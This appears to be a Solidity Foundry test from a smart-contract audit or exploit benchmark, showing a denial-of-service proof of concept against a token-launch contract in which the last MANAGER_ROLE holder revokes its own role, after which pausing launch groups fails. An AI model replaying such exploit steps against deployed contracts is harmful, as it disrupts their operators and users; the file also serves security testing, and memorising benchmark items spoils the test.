// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_530_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        bytes32 group1 = "group1";
        bytes32 group2 = "group2";
        _createGroup(group1);
        _createGroup(group2);

        bytes32 managerRole = launch.MANAGER_ROLE();

        // Make admin the sole MANAGER_ROLE holder
        vm.prank(admin.addr);
        launch.revokeRole(managerRole, manager);

        _attacker(admin.addr);

        bytes memory data1 = abi.encodeWithSelector(
            Launch.setLaunchGroupStatus.selector, group1, LaunchGroupStatus.PAUSED
        );
        vm.prank(admin.addr);
        bool okBefore = _probe("manager_status", address(launch), data1);
        assertTrue(okBefore, "probe1 failed");

        // Attack: last MANAGER_ROLE member self-removes
        vm.prank(admin.addr);
        launch.revokeRole(managerRole, admin.addr);

        bytes memory data2 = abi.encodeWithSelector(
            Launch.setLaunchGroupStatus.selector, group2, LaunchGroupStatus.PAUSED
        );
        vm.prank(admin.addr);
        bool okAfter = _probe("manager_status", address(launch), data2);
        assertFalse(okAfter, "DoS not demonstrated: manager still works");
    }

    function _createGroup(bytes32 groupId) private {
        CurrencyConfig memory currencyConfig =
            CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.PENDING
        });
        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(currency), currencyConfig, settings);
    }
}

